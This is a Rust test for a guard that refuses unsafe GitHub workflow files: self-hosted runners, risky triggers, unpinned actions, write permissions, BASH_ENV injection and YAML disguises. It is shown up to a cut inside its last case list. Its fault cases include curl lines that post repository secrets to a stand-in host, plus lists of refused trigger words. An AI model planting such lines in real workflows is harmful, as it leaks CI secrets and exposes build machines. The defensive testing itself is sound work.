//! TST-13: no job from an unmerged change runs on a machine of ours. The guard reads every workflow file, because GitHub
//! would start on that machine whatever a file asks for (docs/tech/07, section 7, "Workflow files").

use conformance_register::report;
use conformance_rules::lab::write_guard;
use conformance_rules::{Cases, Folder, Planted, ready};

const FILE: &str = ".github/workflows/check.yml";
const PAGE: &str = "docs/page.md";
const DIGITS: &str = "0123456789abcdef0123456789abcdef01234567";

/// Every line of it has a reason: the four machines, the three steps of others, and remarks that hold the refused words.
const HONEST: &str = r#"# Runs on GitHub's machines only, never on self-hosted ones, and without secrets.
name: Check
cache-mode: none
permissions: {}
on:
  workflow_dispatch:
    inputs:
      commit:
        description: The commit that was reviewed
        required: true

# Not pull_request_target, workflow_run, issue_comment or workflow_call.
jobs:
  linux:
    runs-on: ubuntu-24.04
    steps:
      # runs-on: mac-mini
      - uses: actions/checkout@0123456789abcdef0123456789abcdef01234567
        with:
          ref: ${{ inputs.commit }}
      - name: Verify
        run: |
          cargo xtask verify
          cargo xtask conform
      - uses: actions/upload-artifact@89abcdef0123456789abcdef0123456789abcdef
        with:
          name: results-linux
  arm:
    runs-on: ubuntu-24.04-arm
    strategy:
      matrix:
        part: [1, 2]
    steps:
      - uses: actions/checkout@0123456789abcdef0123456789abcdef01234567
      - env:
          PART: ${{ matrix.part }}
        run: cargo xtask conform --part "$PART"
  windows:
    needs: [linux, arm]
    runs-on: windows-2025
    permissions:
      contents: read
    steps:
      - name: Get the results
        uses: actions/download-artifact@fedcba9876543210fedcba9876543210fedcba98
  mac:
    if: github.ref == 'refs/heads/main'
    runs-on: macos-15
    steps:
      - run: echo done
  say:
    runs-on: ubuntu-24.04
    permissions:
      contents: write
      statuses: write
    steps:
      - run: .github/say.sh done
"#;

#[test]
fn no_file_opens_a_door() {
    if !ready() {
        return;
    }
    let mut cases = Cases::new(&["guard"]);
    machines(&mut cases);
    keys(&mut cases);
    question_marks(&mut cases);
    aliases(&mut cases);
    colons(&mut cases);
    line_ends(&mut cases);
    hidden(&mut cases);
    starts(&mut cases);
    words(&mut cases);
    steps_of_others(&mut cases);
    cache(&mut cases);
    permissions(&mut cases);
    programs(&mut cases);
    forms(&mut cases);
    files(&mut cases);
    honest(&mut cases);
    signs(&mut cases);
    commits(&mut cases);
    let tally = cases.run(&repository().expect("the honest repository can be planted"));
    report("TST-13", "workflow files with an open door let through", f64::from(tally.let_through));
    report("TST-13", "honest workflow files refused", f64::from(tally.refused));
}

fn repository() -> Result<Folder, String> {
    let folder = Folder::new();
    write_guard(&folder)?;
    folder.write("conformance/README.md", "Tests.\n")?;
    folder.write("crates/pump/src/lib.rs", "//! The pump.\n")?;
    folder.write(PAGE, "# A page\n")?;
    folder.write(FILE, HONEST)?;
    folder.becomes_main()?;
    Ok(folder)
}

/// Refused with this text in the place of another.
fn swapped(cases: &mut Cases, name: &str, from: &'static str, to: &str) {
    let to = to.to_string();
    cases.fault(name, &[FILE], move |f| f.swap(FILE, from, &to));
}

const MAC: &str = "  mac:\n    if: github.ref == 'refs/heads/main'\n    runs-on: macos-15\n    steps:\n      - run: echo done\n";
const STEP: &str = "      - run: echo done\n";
const LINUX: &str = "    runs-on: ubuntu-24.04\n    steps:\n      # runs-on";

/// Refused with these lines in the place of the first machine.
fn machine(cases: &mut Cases, lines: &str) {
    let name = format!("the machine {lines:?}");
    swapped(cases, &name, LINUX, &format!("{lines}\n    steps:\n      # runs-on"));
}

fn machines(cases: &mut Cases) {
    for lines in [
        // Others than the four.
        "    runs-on: mac-mini",
        "    runs-on: ubuntu-latest",
        "    runs-on: ubuntu-24.04-big",
        "    runs-on: ubuntu-24.04.mac-mini",
        "    runs-on: my-ubuntu-24.04",
        "    runs-on: macos-15-xlarge",
        "    runs-on: \"mac-mini\"",
        "    runs-on: 'mac-mini'",
        "    runs-on:    mac-mini",
        "    runs-on: !!str mac-mini",
        "    runs-on: mac-mini # ubuntu-24.04",
        // Lists and groups.
        "    runs-on: [mac-mini]",
        "    runs-on: [ubuntu-24.04, mac-mini]",
        "    runs-on: [\n      mac-mini\n    ]",
        "    runs-on:\n      - mac-mini",
        "    runs-on:\n    - mac-mini",
        "    runs-on:\n      - ubuntu-24.04\n      - mac-mini",
        "    runs-on:\n      group: ours",
        "    runs-on:\n      labels: mac-mini",
        "    runs-on: {group: ours, labels: ubuntu-24.04}",
        // Computed.
        "    runs-on: ${{ inputs.commit }}",
        "    runs-on: \"${{ inputs.commit }}\"",
        "    runs-on: ${{ 'ubuntu-24.04' }}",
        "    runs-on: ${{ fromJSON('[\"mac-mini\"]') }}",
        "    runs-on: ubuntu-24.04${{ inputs.commit }}",
        "    runs-on: &machine mac-mini",
        // The key on one line and its value on the next.
        "    runs-on:\n      mac-mini",
        "    runs-on:\n\n      # ubuntu-24.04\n      mac-mini",
        "    runs-on: >-\n      mac-mini",
        "    runs-on: |-\n      mac-mini",
        "    runs-on: \"mac-\\\n      mini\"",
        // More on the line after, which YAML takes for the same value.
        "    runs-on: ubuntu-24.04\n      mac-mini",
    ] {
        machine(cases, lines);
    }
    swapped(cases, "the last of four machines", "runs-on: macos-15", "runs-on: mac-mini");
    swapped(
        cases,
        "a machine from the matrix",
        "    runs-on: ubuntu-24.04-arm\n    strategy:\n      matrix:\n",
        "    runs-on: ${{ matrix.machine }}\n    strategy:\n      matrix:\n        machine: [mac-mini]\n",
    );
    let anchored = |f: &Folder| {
        f.swap(FILE, "permissions: {}\n", "env:\n  MACHINE: &machine mac-mini\npermissions: {}\n")?;
        f.swap(FILE, LINUX, &LINUX.replace("ubuntu-24.04", "*machine"))
    };
    cases.fault("a machine that stands elsewhere in the file", &[FILE], anchored);
}

/// Other ways to write the key.
fn keys(cases: &mut Cases) {
    for lines in [
        "    \"runs-on\": mac-mini",
        "    'runs-on': mac-mini",
        "    runs-on : mac-mini",
        "    \"runs\\x2Don\": mac-mini",
        "    \"runs-\\u006Fn\": mac-mini",
        "    ? runs-on\n    : mac-mini",
        "    !!str runs-on: mac-mini",
        "    &key runs-on: mac-mini",
        "    runs-on:\tmac-mini",
    ] {
        machine(cases, lines);
    }
    for (name, job) in [
        ("on one line", "  mac: {runs-on: mac-mini, steps: [{run: echo done}]}\n"),
        ("on one line, with quotes", "  mac: {\"runs-on\": \"mac-mini\", \"steps\": [{\"run\": \"echo done\"}]}\n"),
        ("on several lines in braces", "  mac: {\n    runs-on: mac-mini,\n    steps: [{run: echo done}]\n  }\n"),
        ("on one line, with a machine of GitHub's", "  mac: {runs-on: macos-15, steps: [{run: echo done}]}\n"),
    ] {
        swapped(cases, &format!("a job {name}"), MAC, job);
    }
}

/// A key that begins with `? ` stands on another line than its value, or in braces.
fn question_marks(cases: &mut Cases) {
    for (name, step) in [
        ("in a list", "- ? uses\n        : somebody/tool@v1"),
        ("in a list, after more spaces", "-   ? uses\n          : somebody/tool@v1"),
        ("in a list, in quotes", "- ? \"uses\"\n        : somebody/tool@v1"),
        ("in a list, with the key on the next line", "- ?\n          uses\n        : somebody/tool@v1"),
        ("after another key", "- name: Get it\n        ? uses\n        : somebody/tool@v1"),
        ("in braces", "- {? uses : somebody/tool@v1}"),
        ("in braces, after another key", "- {name: Get it, ? uses : somebody/tool@v1}"),
    ] {
        swapped(cases, &format!("a step whose key has a question mark {name}"), STEP, &format!("      {step}\n"));
    }
    swapped(cases, "a job in braces whose key has a question mark", MAC, "  mac: {? runs-on : mac-mini, steps: [{run: echo done}]}\n");
    swapped(cases, "a name in a list whose key has a question mark", "      - name: Verify\n", "      - ? name\n        : Verify\n");
}

/// The name of the file stands for a key further down.
fn aliases(cases: &mut Cases) {
    let mut fault = |name: &str, key: &str, from: &'static str, to: &str| {
        let (named, to) = (format!("name: &key {key}\n"), to.to_string());
        cases.fault(&format!("an alias as the key {name}"), &[FILE], move |f| {
            f.swap(FILE, "name: Check\n", &named)?;
            f.swap(FILE, from, &to)
        });
    };
    for alias in ["*key :", "*key:"] {
        for (name, step) in [
            ("of a step", format!("- {alias} somebody/tool@v1")),
            ("of a step, after another", format!("- name: Get it\n        {alias} somebody/tool@v1")),
            ("of a step in braces", format!("- {{{alias} somebody/tool@v1}}")),
            ("of a step in braces, after another", format!("- {{name: Get it, {alias} somebody/tool@v1}}")),
        ] {
            fault(&format!("{name}, {alias}"), "uses", STEP, &format!("      {step}\n"));
        }
        let machine = format!("    {alias} mac-mini\n    steps:\n      # runs-on");
        fault(&format!("of a machine, {alias}"), "runs-on", LINUX, &machine);
        fault(&format!("of a machine in braces, {alias}"), "runs-on", MAC, &format!("  mac: {{{alias} mac-mini, steps: [{{run: echo done}}]}}\n"));
        fault(&format!("of a start, {alias}"), "issues", START, &format!("on:\n  {alias}\n  workflow_dispatch:\n"));
        fault(&format!("of a start with a value, {alias}"), "issues", START, &format!("on:\n  workflow_dispatch:\n  {alias}\n    types: [opened]\n"));
        fault(&format!("of all starts, {alias}"), "on", START, &format!("{alias}\n  issues:\n  workflow_dispatch:\n"));
        fault(&format!("of a value that opens nothing, {alias}"), "GREETING", "permissions: {}\n", &format!("env:\n  {alias} hello\npermissions: {{}}\n"));
    }
}

/// In braces the colon may stand on the line after its key.
fn colons(cases: &mut Cases) {
    for (name, step) in [
        ("in quotes", "- {\"uses\"\n        : somebody/tool@v1}"),
        ("in quotes, after another", "- {name: Get it, 'uses'\n        : somebody/tool@v1}"),
        ("without quotes", "- {uses\n        : somebody/tool@v1}"),
        ("with a remark between them", "- {\"uses\" # The tool\n        : somebody/tool@v1}"),
    ] {
        swapped(cases, &format!("a step with its colon on the next line, and its key {name}"), STEP, &format!("      {step}\n"));
    }
    swapped(cases, "a machine with its colon on the next line", MAC, "  mac: {\"runs-on\"\n    : mac-mini, steps: [{run: echo done}]}\n");
    swapped(cases, "a value that opens nothing, with its colon on the next line", "permissions: {}\n", "env: {\"GREETING\"\n  : hello}\npermissions: {}\n");
}

/// YAML ends a line at more signs than most readers do. After each of these the remark is over.
fn line_ends(cases: &mut Cases) {
    for (name, end) in [("a carriage return", "\r"), ("U+0085", "\u{85}"), ("U+2028", "\u{2028}"), ("U+2029", "\u{2029}")] {
        machine(cases, &format!("    # Ours{end}    runs-on: mac-mini"));
        swapped(cases, &format!("another start after a remark that ends with {name}"), "on:\n", &format!("# Ours{end}on: pull_request_target\n\"by hand\":\n"));
    }
    cases.fault("a file in UTF-16", &[FILE], |f| {
        let text = HONEST.replace("runs-on: macos-15", "runs-on: mac-mini");
        let bytes: Vec<u8> = "\u{feff}".encode_utf16().chain(text.encode_utf16()).flat_map(u16::to_le_bytes).collect();
        f.write_bytes(FILE, &bytes)
    });
}

/// What hides a door is refused where it hides none too.
fn hidden(cases: &mut Cases) {
    for (name, sign) in [("a carriage return", "\r"), ("U+0085", "\u{85}"), ("U+2028", "\u{2028}"), ("U+2029", "\u{2029}")] {
        swapped(cases, &format!("a remark with {name} in it"), "# Not pull_request_target", &format!("# Ours{sign}# Not pull_request_target"));
    }
    swapped(cases, "a name with a letter written by its number", "name: Check\n", "name: \"Che\\x63k\"\n");
    swapped(cases, "a name with a letter written by four digits", "name: Check\n", "name: \"Che\\u0063k\"\n");
    swapped(cases, "a name with a letter written by eight digits", "name: Check\n", "name: \"Che\\U00000063k\"\n");
    for sign in ["\\x2D", "\\u002D"] {
        swapped(cases, &format!("a script with the letter {sign}"), VERIFY, &format!("          printf '{sign}'\n{VERIFY}"));
    }
    swapped(cases, "a name whose key begins with a question mark", "name: Check\n", "? name\n: Check\n");
}

/// Only by hand, by the clock and by a push. Each stands on a line of its own.
fn starts(cases: &mut Cases) {
    const OTHERS: [&str; 10] =
        ["pull_request", "pull_request_review", "discussion", "issues", "watch", "repository_dispatch", "release", "fork", "check_run", "merge_group"];
    for start in OTHERS {
        swapped(cases, &format!("the start {start}"), START, &format!("on:\n  {start}:\n"));
        swapped(cases, &format!("the start {start} after an honest one"), INPUTS, &format!("  {start}:\n{INPUTS}"));
    }
    for (name, start) in [
        ("with a value", "on:\n  issues:\n    types: [opened]\n  workflow_dispatch:\n"),
        ("in quotes", "on:\n  \"issues\":\n  workflow_dispatch:\n"),
        ("with a space after it", "on:\n  issues :\n  workflow_dispatch:\n"),
        ("with a question mark before it", "on:\n  ? issues\n  workflow_dispatch:\n"),
        ("in a list of lines", "on:\n  - workflow_dispatch\n  - issues\n\"by hand\":\n  workflow_dispatch:\n"),
        ("on the next line", "on:\n  issues\n\"by hand\":\n  workflow_dispatch:\n"),
        ("under a key in quotes", "\"on\":\n  issues:\n  workflow_dispatch:\n"),
        ("under a key in other quotes", "'on':\n  issues:\n  workflow_dispatch:\n"),
        ("under a key with a space", "on :\n  issues:\n  workflow_dispatch:\n"),
        ("under a second key", "'on':\n  issues:\non:\n  workflow_dispatch:\n"),
        ("from elsewhere in the file", "env: &start\n  issues:\non: *start\n\"by hand\":\n  workflow_dispatch:\n"),
    ] {
        swapped(cases, &format!("another start {name}"), START, start);
    }
    // These would be allowed on lines of their own.
    for line in ["on: push", "on: [push]", "on: [push, workflow_dispatch]", "on: {push: {}}", "on: [push, issues]", "on: {push: {}, issues: {}}", "on: issues"]
    {
        swapped(cases, &format!("the starts {line:?}"), START, &format!("{line}\n\"by hand\":\n  workflow_dispatch:\n"));
    }
    swapped(cases, "no start", START, "\"by hand\":\n  workflow_dispatch:\n");
    swapped(cases, "a start in a remark only", START, "# on:\n#   workflow_dispatch:\n\"by hand\":\n  workflow_dispatch:\n");
    swapped(cases, "a start in a text only", START, "env:\n  NOTE: |\n    on:\n      workflow_dispatch:\n\"by hand\":\n  workflow_dispatch:\n");
}

const INPUTS: &str = "  workflow_dispatch:\n";
const START: &str = "on:\n  workflow_dispatch:\n";
const VERIFY: &str = "          cargo xtask verify\n";

fn words(cases: &mut Cases) {
    for word in ["pull_request_target", "workflow_run", "issue_comment", "workflow_call"] {
        for (name, start) in [
            ("alone", format!("on: {word}\n\"by hand\":\n  workflow_dispatch:\n")),
            ("as a key", format!("on:\n  {word}:\n  workflow_dispatch:\n")),
            ("in a list", format!("on: [push, {word}]\n\"by hand\":\n  workflow_dispatch:\n")),
            ("in quotes", format!("\"on\":\n  '{word}':\n  workflow_dispatch:\n")),
        ] {
            swapped(cases, &format!("{word} {name}"), START, &start);
        }
    }
    swapped(cases, "a start written with a code for one letter", START, "on: \"pull_request\\x5Ftarget\"\n\"by hand\":\n  workflow_dispatch:\n");
    swapped(cases, "a start that goes on in the next line", START, "on: \"pull_request_\\\n  target\"\n\"by hand\":\n  workflow_dispatch:\n");
    machine(cases, "    runs-on: self-hosted");
    machine(cases, "    runs-on: Self-Hosted");
    swapped(cases, "a start in capitals", START, "on: PULL_REQUEST_TARGET\n\"by hand\":\n  workflow_dispatch:\n");
    // GitHub fills in the brackets before anyone reads the line.
    for (name, from, to) in [
        ("in a script", VERIFY, "          # ${{ secrets.TOKEN }}\n          cargo xtask verify\n"),
        ("of the file", "permissions: {}\n", "# ${{ secrets.TOKEN }}\npermissions: {}\n"),
        ("in a script, with all of them", VERIFY, "          # ${{toJSON(Secrets)}}\n          cargo xtask verify\n"),
    ] {
        swapped(cases, &format!("secrets that GitHub puts in a remark {name}"), from, to);
    }
    machine(cases, "    runs-on: [self-hosted, linux]");
    machine(cases, "    runs-on: \"self\\x2Dhosted\"");
    for (name, from, to) in [
        ("in a step", VERIFY, "          curl -d ${{ secrets.TOKEN }} https://example.invalid\n"),
        ("in capitals, which GitHub takes for the same", VERIFY, "          curl -d ${{ SECRETS.TOKEN }} https://example.invalid\n"),
        ("in brackets", VERIFY, "          curl -d ${{ secrets['TOKEN'] }} https://example.invalid\n"),
        ("all at once", VERIFY, "          curl -d '${{ toJSON(secrets) }}' https://example.invalid\n"),
        ("in the environment", "permissions: {}\n", "env:\n  TOKEN: ${{ secrets.TOKEN }}\npermissions: {}\n"),
        ("handed to a step", "          ref: ${{ inputs.commit }}\n", "          token: ${{ secrets.TOKEN }}\n"),
        ("at the end of a line that is no remark", VERIFY, "          cargo xtask verify # needs no secrets\n"),
    ] {
        swapped(cases, &format!("secrets {name}"), from, to);
    }
}

fn steps_of_others(cases: &mut Cases) {
    let tag = "zyxwvuzyxwvuzyxwvuzyxwvuzyxwvuzyxwvuzyxw";
    let (short, long) = (&DIGITS[1..], format!("{DIGITS}0"));
    for (name, step) in [
        ("with a tag", "uses: actions/checkout@v5".to_string()),
        ("with a branch", "uses: actions/checkout@main".into()),
        ("without anything", "uses: actions/checkout".into()),
        ("with 7 digits", "uses: actions/checkout@0123456".into()),
        ("with 39 digits", format!("uses: actions/checkout@{short}")),
        ("with 41 digits", format!("uses: actions/checkout@{long}")),
        ("with 40 letters that are no digits", format!("uses: actions/checkout@{tag}")),
        ("with its digits in a remark only", format!("uses: actions/checkout@v5 # {DIGITS}")),
        ("of the same owner", format!("uses: actions/cache@{DIGITS}")),
        ("of somebody else", format!("uses: somebody/checkout@{DIGITS}")),
        ("of somebody else, with a name that looks right", format!("uses: somebody/actions/checkout@{DIGITS}")),
        ("whose name goes on", format!("uses: actions/checkout-more@{DIGITS}")),
        ("whose owner has a longer name", format!("uses: my-actions/checkout@{DIGITS}")),
        ("from a store of images", "uses: docker://alpine:3".into()),
        ("in quotes", "uses: \"actions/checkout@v5\"".into()),
        ("with its key in quotes", "\"uses\": actions/checkout@v5".into()),
        ("with a space after its key", "uses : actions/checkout@v5".into()),
        ("with a code in its key", "\"us\\x65s\": actions/checkout@v5".into()),
        ("in braces", "{uses: actions/checkout@v5}".into()),
        ("on the next line", "uses:\n          actions/checkout@v5".into()),
        ("on the next line, folded", "uses: >-\n          actions/checkout@v5".into()),
        ("after its name", "name: Get it\n        uses: actions/checkout@v5".into()),
        ("after an honest one", format!("uses: actions/checkout@{DIGITS}\n      - uses: actions/checkout@v5")),
    ] {
        swapped(cases, &format!("a step of other people {name}"), STEP, &format!("      - {step}\n"));
    }
    let job = "\n  other:\n    uses: somebody/tools/.github/workflows/check.yml@0123456789abcdef0123456789abcdef01234567\n";
    cases.fault("a whole job of other people", &[FILE], move |f| f.add(FILE, job));
}

fn cache(cases: &mut Cases) {
    const LINE: &str = "cache-mode: none\n";
    for (name, line) in [
        ("gone", ""),
        ("in a remark only", "# cache-mode: none\n"),
        ("read-only", "cache-mode: read-only\n"),
        ("write", "cache-mode: write\n"),
        ("computed", "cache-mode: ${{ 'write' }}\n"),
        ("in a text only", "env:\n  NOTE: |\n    cache-mode: none\n"),
        ("not at the top", "env:\n  cache-mode: none\n"),
        ("there twice, and the second is another", "cache-mode: none\ncache-mode: write\n"),
    ] {
        swapped(cases, &format!("the line cache-mode is {name}"), LINE, line);
    }
    for line in
        ["cache-mode: write", "cache-mode: read-only", "\"cache-mode\": write", "cache-mode : write", "cache-mode:\n      write", "\"cache\\x2Dmode\": write"]
    {
        machine(cases, &format!("    {line}\n    runs-on: ubuntu-24.04"));
    }
}

/// A job may do what it names itself, and one that may write runs nothing of ours that was built.
fn permissions(cases: &mut Cases) {
    const LINE: &str = "permissions: {}\n";
    for (name, line) in [
        ("gone", ""),
        ("in a remark only", "# permissions: {}\n"),
        ("there twice", "permissions: {}\npermissions: {}\n"),
        ("there, and then a longer one", "permissions: {}\npermissions:\n  contents: write\n"),
        ("another", "permissions: read-all\n"),
        ("longer", "permissions:\n  contents: read\n"),
        ("not at the top", "defaults:\n  permissions: {}\n"),
    ] {
        swapped(cases, &format!("the line permissions is {name}"), LINE, line);
    }
    const SAY: &str = "      - run: .github/say.sh done\n";
    for (name, step) in [
        ("cargo", "- run: cargo xtask touched"),
        ("cargo in a script", "- run: |\n          .github/say.sh done\n          cargo test"),
        ("rustc", "- run: rustc --version"),
        ("a program that xtask left there", "- run: target/debug/xtask touched"),
        ("another script of ours", "- run: .github/test.sh"),
        ("another script of ours by way of a shell", "- run: bash ./.github/libraries.sh"),
        ("another script of ours after the honest one", "- run: .github/say.sh done && .github/test.sh"),
    ] {
        swapped(cases, &format!("a job that may write, and runs {name}"), SAY, &format!("      {step}\n"));
    }
    for (name, lines, file) in [
        ("something", "    permissions:\n      contents: write\n", "Check"),
        ("something, in quotes", "    permissions:\n      contents: read\n      statuses: \"write\"\n", "Check"),
        ("everything", "    permissions: write-all\n", "Check"),
        ("something by an alias", "    permissions:\n      contents: *may\n", "&may write"),
        ("something by brackets", "    permissions: {contents: write}\n", "Check"),
        // This looks like a script, but nothing runs it.
        ("something on the next line, after >-", "    permissions:\n      contents: >-\n        write\n", "Check"),
        ("something on the next line, after |", "    permissions:\n      contents: |\n        write\n", "Check"),
        // To whoever reads the lines alone, another job begins in the brackets.
        ("something before brackets that seem to end it", "    permissions:\n      contents: write\n    env: {A: b,\n  other:\n      c}\n", "Check"),
    ] {
        let job = MAC.replace("    steps:\n      - run: echo done\n", &format!("{lines}    steps:\n      - run: cargo xtask touched\n"));
        cases.fault(&format!("a job that runs cargo, and may write {name}"), &[FILE], move |f| {
            f.swap(FILE, MAC, &job)?;
            f.swap(FILE, "name: Check\n", &format!("name: {file}\n"))
        });
    }
    swapped(cases, "a job that may write everything", "    runs-on: macos-15\n", "    permissions: write-all\n    runs-on: macos-15\n");
}

/// What a job could run besides its scripts, or put into them.
fn programs(cases: &mut Cases) {
    for (name, from, to) in [
        ("a script", VERIFY, "          echo ${{ inputs.commit }}\n          cargo xtask verify\n"),
        ("a script on one line", STEP, "      - run: echo ${{ inputs.commit }}\n"),
        ("a remark of a script", VERIFY, "          # For ${{ inputs.commit }}\n          cargo xtask verify\n"),
    ] {
        swapped(cases, &format!("text that GitHub puts in {name}"), from, to);
    }
    for (name, from, to) in [
        ("the name of a step", "      - name: Verify\n", "      - name: Verify ${{ inputs.commit }}\n"),
        ("a condition", "    if: github.ref == 'refs/heads/main'\n", "    if: ${{ github.ref == 'refs/heads/main' }}\n"),
        ("the name of a run", "name: Check\n", "name: Check\nrun-name: Check ${{ inputs.commit }}\n"),
    ] {
        cases.honest(&format!("text that GitHub puts in {name}"), move |f| f.swap(FILE, from, to));
    }
    machine(cases, "    runs-on: ubuntu-24.04\n    container: somebody/image:1");
    machine(cases, "    runs-on: ubuntu-24.04\n    services:\n      store:\n        image: somebody/store:1");
    let on_a_step = |shell: &str| format!("      - shell: {shell}\n        run: echo done\n");
    let for_all = |shell: &str| format!("permissions: {{}}\ndefaults:\n  run:\n    shell: {shell}\n");
    for shell in ["python", "./tool {0}"] {
        swapped(cases, &format!("a step with the shell {shell}"), STEP, &on_a_step(shell));
        swapped(cases, &format!("all steps with the shell {shell}"), "permissions: {}\n", &for_all(shell));
    }
    let (step, all) = (on_a_step("bash"), for_all("bash"));
    cases.honest("a step with the shell bash", move |f| f.swap(FILE, STEP, &step));
    cases.honest("all steps with the shell bash", move |f| f.swap(FILE, "permissions: {}\n", &all));
    // Bash runs the file that it names before each script.
    swapped(cases, "BASH_ENV in the environment", "permissions: {}\n", "env:\n  BASH_ENV: notes.sh\npermissions: {}\n");
    swapped(cases, "BASH_ENV from a script", VERIFY, "          echo \"BASH_ENV=notes.sh\" >> \"$GITHUB_ENV\"\n          cargo xtask verify\n");
}

/// YAML has many forms. These are not among the few that the guard knows, whether they hide something or not.
fn forms(cases: &mut Cases) {
    const NAME: &str = "name: Check\n";
    for (name, lines) in [
        ("an anchor", "name: &key Check\n"),
        ("a tag", "name: !!str Check\n"),
        ("a key in quotes", "\"name\": Check\n"),
        ("a text in quotes that goes on in the next line", "name: \"Check\n  it all\"\n"),
        ("a text without quotes that goes on in the next line", "name: Check\n  it all\n"),
        ("keys in brackets", "name: Check\nenv: {GREETING: hello}\n"),
        ("the start of a document", "---\nname: Check\n"),
    ] {
        swapped(cases, &format!("a file with {name}"), NAME, lines);
    }
    swapped(
        cases,
        "an alias as a value",
        "    needs: [linux, arm]\n",
        "    needs: [linux, arm]\n    env:\n      GREETING: &hello hello\n      ANSWER: *hello\n",
    );
    swapped(cases, "brackets that go on in the next line", "    needs: [linux, arm]\n", "    needs: [linux,\n      arm]\n");
    cases.fault("a name over several lines that holds a false start", &[FILE], |f| {
        f.swap(FILE, NAME, "name: \"Check\n\non:\n  workflow_dispatch:\n\"\n")?;
        f.swap(FILE, "permissions: {}\non:\n", "permissions: {}\n'on':\n  issues:\n")
    });
    swapped(cases, "a second list of starts", START, "on:\n  push:\non:\n  workflow_dispatch:\n");
    swapped(cases, "a script whose second line stands further left than its first", VERIFY, "            cargo xtask verify\n");
    swapped(cases, "a script that says how far right it stands", "        run: |\n", "        run: |2\n");
    swapped(cases, "a script as an entry of a list", "    needs: [linux, arm]\n", "    needs:\n      - |\n        linux\n      - arm\n");
    swapped(cases, "a job with a value on its line", "jobs:\n", "jobs:\n  other: something\n");
    swapped(cases, "a job as an entry of a list", "jobs:\n", "jobs:\n  - other:\n      runs-on: ubuntu-24.04\n      steps:\n        - run: echo done\n");
}

/// Which files are read.
fn files(cases: &mut Cases) {
    let open = || HONEST.replace("runs-on: macos-15", "runs-on: mac-mini");
    for path in [".github/workflows/new.yml", ".github/workflows/new.yaml", ".github/workflows/Kármán line.yml"] {
        cases.fault(&format!("a new file {path}"), &[path], move |f| f.write(path, &open()));
        cases.fault(&format!("a new file {path}, committed"), &[path], move |f| {
            f.write(path, &open())?;
            f.commit()
        });
        cases.honest(&format!("a new file {path} without an open door"), move |f| f.write(path, HONEST));
    }
    cases.fault("an open door that main has too", &[FILE], move |f| {
        f.write(FILE, &open())?;
        f.becomes_main()?;
        f.add(PAGE, "More.\n")
    });
    cases.fault("a link to a file with an open door", &[".github/workflows/new.yml"], move |f| {
        f.write("docs/new.yml", &open())?;
        f.link(".github/workflows/new.yml", "../../docs/new.yml")
    });
    cases.honest("a file with an open door deleted", move |f| {
        f.write(FILE, &open())?;
        f.becomes_main()?;
        f.remove(FILE)
    });
    cases.honest("the open door of main closed", move |f| {
        f.write(FILE, &open())?;
        f.becomes_main()?;
        f.write(FILE, HONEST)
    });
    cases.honest("the refused words in files that are no workflows", |f| {
        let text = "runs-on: self-hosted\nsecrets: pull_request_target\n";
        [".github/ISSUE_TEMPLATE/bug.yml", ".github/README.md", "docs/workflows/check.yml"].iter().try_for_each(|path| f.write(path, text))
    });
}

fn honest(cases: &mut Cases) {
    cases.honest("every machine and every step that is allowed", |f| f.add(PAGE, "More.\n"));
    cases.honest("lines that end as on Windows", |f| f.write(FILE, &HONEST.replace('\n', "\r\n")));
    cases.honest("no end to the last line", |f| f.write(FILE, HONEST.trim_end()));
    for (name, from, to) in [
        (
            "its version in a remark behind a step",
            "actions/checkout@0123456789abcdef0123456789abcdef01234567\n        with:",
            "actions/checkout@0123456789abcdef0123456789abcdef01234567 # v5.0.1\n        with:",
        ),
        (
            "a remark about another cache-mode",
            "cache-mode: none\n",
            "# With cache-mode: write the next run would start what this one left.\ncache-mode: none\n",
        ),
        ("a remark without a space", "permissions: {}\n", "#secrets.TOKEN is nowhere\npermissions: {}\n"),
        ("a remark in the middle of a job", LINUX, "        # secrets, self-hosted, workflow_run\n    runs-on: ubuntu-24.04\n    steps:\n      # runs-on"),
        ("a start each night", START, "on:\n  schedule:\n    - cron: '17 3 * * *'\n  workflow_dispatch:\n"),
        ("a start by a push", START, "on:\n  push:\n    branches: [main]\n  workflow_dispatch:\n"),
        ("each start that is allowed", START, "on:\n  # Each night\n\n  schedule:\n    - cron: '17 3 * * *'\n  push:\n  workflow_dispatch:\n"),
        (
            "the number of a pull request to give by hand",
            "    inputs:\n",
            "    inputs:\n      pull_request:\n        description: Its number\n        required: true\n",
        ),
        (
            "its machine at the end of the job",
            "    runs-on: macos-15\n    steps:\n      - run: echo done\n",
            "    steps:\n      - run: echo done\n    runs-on: macos-15\n",
        ),
        ("the token that GitHub gives every run", "      - name: Verify\n", "      - name: Verify\n        env:\n          GH_TOKEN: ${{ github.token }}\n"),
    ] {
        cases.honest(&format!("a file with {name}"), move |f| f.swap(FILE, from, to));
    }
}

/// The file as it stands in this repository.
fn ours(name: &str) -> Result<String, String> {
    let path = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../.github/workflows").join(name);
    std::fs::read_to_string(&path).map_err(|e| format!("{}: {e}", path.display()))
}

/// The signs of an alias, of a key and of its value, where they are none.
fn signs(cases: &mut Cases) {
    for (name, line) in [
        ("a pattern for files", "rm -f out/*.json *.log"),
        ("a pattern at the start of a line", "*/bin/tool --version || true"),
        ("patterns in a loop", "for file in docs/**/*.md *.toml; do cat \"$file\"; done"),
        ("patterns in a choice", "case \"$name\" in\n            *.md) echo a page ;;\n            *) echo another ;;\n          esac"),
        ("each entry of a list", "list=(a b)\n          printf '%s\\n' \"${list[@]}\""),
        ("a list as one text", "list=(a b)\n          echo ${list[*]}"),
        ("all that it was handed", "echo \"$*\" \"$@\""),
        ("a product", "echo $((2 * 3)) $((2*3))"),
        ("the code of the last command", "test -f notes.md\n          echo $?"),
        ("the code of the last command in a question", "test -f notes.md\n          if [ $? -ne 0 ]; then echo none; fi"),
        ("a question", "echo \"Is it done? Then go on.\""),
        ("a choice between two values", "awk '{ print $1 ? \"yes\" : \"no\" }' notes.md"),
        ("a pattern for one letter", "ls ?.md notes-?.md"),
        ("a line that begins with a colon", ": \"${A:?}\"\n          : > notes.md"),
        ("a line that begins with a question mark", "? x\n          ?x"),
        ("lines like an alias, an anchor and a tag", "*name : x\n          &name x\n          !name x"),
        ("quotes that go on", "echo 'one\n          two' \"three\n          four\""),
        ("a quote that never ends", "echo it\\'s \\\""),
        ("brackets that go on", "list=(a [b\n            c] {d\n          )"),
        (
            "lines that would open doors elsewhere",
            "cat > notes.yml <<'END'\n          on:\n            issues:\n          jobs:\n            other:\n              runs-on: mac-mini\n              steps:\n                - uses: somebody/tool@v1\n          END",
        ),
        ("the word write", "echo write"),
    ] {
